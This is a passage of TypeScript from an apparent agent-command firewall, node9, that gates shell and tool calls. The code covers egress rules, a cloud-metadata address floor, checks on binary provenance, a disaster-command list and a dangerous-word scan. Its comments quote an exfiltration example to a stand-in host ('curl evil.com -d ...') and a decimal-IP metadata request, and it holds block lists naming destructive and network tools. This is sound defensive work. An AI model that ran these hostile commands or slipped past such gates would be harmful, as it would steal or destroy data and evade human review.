    // cloud metadata endpoint was reachable in three of the four realistic
    // egress configurations, including the shipped default. It lives here
    // rather than in the orchestrator so `node9 explain`, `simulate` and the
    // posture probes, which call evaluatePolicy directly, inherit one
    // implementation and cannot disagree with the gate.
    //
    // Its own token pass, not extractShellDestinations: parseDestHost requires
    // a dot, so `curl 2852039166/latest/meta-data/` produced no destination at
    // all and was allowed even with that exact string in egress.deny.
    {
      const floor = addressFloor(shellCommand);
      if (floor && builtin && floor.decision !== 'block') return builtin;
      if (floor) return floor;
    }

    // ── Egress / destination control (GAP-5) ────────────────────────────────
    // Gate WHERE network tools send data (curl/wget/scp/ssh/nc) against the
    // egress allow/deny policy. Opt-in (egress.enabled). Catches exfil to an
    // untrusted host even when the payload is dynamic (curl evil.com -d "$(…)")
    // — the destination is literal in the command. 'review' routes to the human
    // via the normal policyResult path (ruleName set ⇒ reliable human review).
    //
    // git is a carrier too (2026-12-13): `git push <url>`, a remote name read
    // from the repository's config, `git remote add <name> <url>`. Its hosts
    // join the shell's here, so they meet the same policy at the same point.
    //
    // One list of destinations for every judge (egress/command.ts): the
    // host's taint x egress check reads the same one.
    if (config.policy.egress?.enabled) {
      const eg = evaluateCommandEgress(
        shellCommand,
        config.policy.egress,
        gitRemoteUrls && cwd ? (q) => gitRemoteUrls(q, cwd) : undefined
      );
      if (eg && !(builtin && eg.verdict !== 'block')) return egressPolicyVerdict(eg);
    }
    if (builtin) return builtin; // the deferred review: nothing blocked

    // ── SSH multi-hop host extraction ─────────────────────────────────────────
    // Runs only for ssh/scp/rsync to extract all involved hosts (including jump hosts).
    // Currently surfaced via tokens for dangerous-word scanning below.
    const firstToken = analyzed.actions[0] ?? '';
    if (['ssh', 'scp', 'rsync'].includes(firstToken)) {
      const rawTokens = shellCommand.trim().split(/\s+/);
      const sshHosts = extractAllSshHosts(rawTokens.slice(1));
      allTokens = allTokens.concat(sshHosts);
    }

    // ── Binary provenance check ───────────────────────────────────────────────
    // Only check absolute paths (e.g. /tmp/curl). Bare command names (npm, curl)
    // require PATH resolution which varies by environment (nvm, volta, CI toolcache)
    // and causes false positives. Skips entirely when no provenance hook is wired.
    if (firstToken && firstToken.startsWith('/') && checkProvenance) {
      const prov = checkProvenance(firstToken, cwd);
      if (prov.trustLevel === 'suspect') {
        // Block all's default for this check is block (levels.ts).
        const v = applyCheckValue(cv('commands.temp-binary'), {
          decision: 'review',
          blockedByLabel: 'Node9: Suspect Binary',
          reason: `Binary "${firstToken}" resolved to ${prov.resolvedPath} — ${prov.reason}`,
          tier: 3,
          checkId: 'commands.temp-binary',
        });
        if (v?.logged) noteLogged(v);
        else if (v) return v;
      }
      if (prov.trustLevel === 'unknown' && isBlockAll(config.settings.mode)) {
        return {
          decision: 'review',
          blockedByLabel: 'Node9: Unknown Binary (strict mode)',
          reason: `Binary "${firstToken}" — ${prov.reason}`,
          tier: 3,
          checkId: 'commands.temp-binary',
        };
      }
    }

    // Strip DML keywords from tokens so user dangerousWords like "delete"/"update"
    // don't re-flag a SQL query that already passed the smart rules check above.
    if (isSqlTool(toolName, layers)) {
      allTokens = allTokens.filter((t) => !SQL_DML_KEYWORDS.has(t.toLowerCase()));
    }
  } else {
    allTokens = tokenize(toolName);

    // Deep scan: if this tool isn't in toolInspection, scan all arg values for dangerous words
    if (args && typeof args === 'object') {
      const flattenedArgs = JSON.stringify(args).toLowerCase();
      const extraTokens = flattenedArgs.split(/[^a-zA-Z0-9]+/).filter((t) => t.length > 1);
      // concat, not push(...spread): a megabyte of arguments yields enough
      // tokens to overflow the call stack, and the hook's outer catch fails
      // open (fw#338 review 3: a 60k-element array was allowed unseen).
      allTokens = allTokens.concat(extraTokens);
    }
  }

  // ── 4. CONTEXTUAL RISK DOWNGRADE ────────────────────────────────────────
  // If the human is typing manually, we only block "Total System Disaster" actions.
  const isManual = agent === 'Terminal';
  if (isManual) {
    const SYSTEM_DISASTER_COMMANDS = ['mkfs', 'shred', 'dd', 'drop', 'truncate', 'purge'];

    const hasSystemDisaster = allTokens.some((t) =>
      SYSTEM_DISASTER_COMMANDS.includes(t.toLowerCase())
    );

    // Catch the most famous disaster: rm -rf /
    const isRootWipe =
      allTokens.includes('rm') && (allTokens.includes('/') || allTokens.includes('/*'));

    if (hasSystemDisaster || isRootWipe) {
      // If it IS a system disaster, return review so the dev gets a
      // "Manual Nuclear Protection" popup as a final safety check.
      return {
        decision: 'review',
        blockedByLabel: 'Manual Nuclear Protection',
        tier: 3,
        checkId: 'commands.disk-destroy',
      };
    }

    // For everything else (docker, psql, rmdir, delete, rm),
    // we trust the human and auto-allow.
    return allowed();
  }

  // ── 5. Sandbox Check (Safe Zones) ───────────────────────────────────────
  if (pathTokens.length > 0 && config.policy.sandboxPaths.length > 0) {
    const allInSandbox = pathTokens.every((p) => matchesPattern(p, config.policy.sandboxPaths));
    if (allInSandbox) return allowed();
  }

  // ── 6. Dangerous Words Evaluation ───────────────────────────────────────
  // The product's own words are `commands.disk-destroy`; a pack's or the
  // config's are `commands.dangerous-word`. A word whose check is off is not
  // scanned at all.
  const wordCheckId = (word: string): string =>
    BUILTIN_DANGEROUS_WORDS.includes(word.toLowerCase())
      ? 'commands.disk-destroy'
      : 'commands.dangerous-word';
  const scannedWords = config.policy.dangerousWords.filter((w) => cv(wordCheckId(w)) !== 'off');
  let matchedDangerousWord: string | undefined;
  const isDangerous = allTokens.some((token) =>
    scannedWords.some((word) => {
      const w = word.toLowerCase();
      const hit =
        token === w ||
        (() => {
          try {
            return new RegExp(`\\b${w}\\b`, 'i').test(token);
          } catch {
            return false;
          }
        })();
      if (hit && !matchedDangerousWord) matchedDangerousWord = word;
      return hit;
    })
  );

  if (isDangerous) {
    // Find which specific field contained the dangerous word for the UI
    let matchedField: string | undefined;
    if (matchedDangerousWord && args && typeof args === 'object' && !Array.isArray(args)) {
      const obj = args as Record<string, unknown>;
      for (const [key, value] of Object.entries(obj)) {
        if (typeof value === 'string') {
          try {
            if (
              new RegExp(
                `\\b${matchedDangerousWord.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}\\b`,
                'i'
              ).test(value)
            ) {
              matchedField = key;
              break;
            }
          } catch {
            /* ignore */
          }
        }
      }
    }
    const id = wordCheckId(matchedDangerousWord ?? '');
    const v = applyCheckValue(cv(id), {
      decision: 'review',
      blockedByLabel: `Project/Global Config — dangerous word: "${matchedDangerousWord}"`,
      matchedWord: matchedDangerousWord,
      matchedField,
      ruleDescription: `This command contains a flagged keyword ("${matchedDangerousWord}") from your node9 config. Review it before allowing.`,
      tier: 6,
      checkId: id,
    });
    if (v?.logged) noteLogged(v);
    else if (v) return v;
  }

  // ── 7. Block all: the catch-all ─────────────────────────────────────────
  if (isBlockAll(config.settings.mode)) {
    if (activeEnvironment?.requireApproval === false) return allowed();
    return {
      decision: 'review',
      blockedByLabel: 'Global Config (Strict Mode Active)',
      tier: 7,
      checkId: 'commands.unknown',
    };
  }

  return allowed();
}

/** Returns true when toolName matches the config's ignoredTools list. */
export function isIgnoredTool(toolName: string, config: PolicyConfig): boolean {
  return matchesPattern(toolName, config.policy.ignoredTools);
}
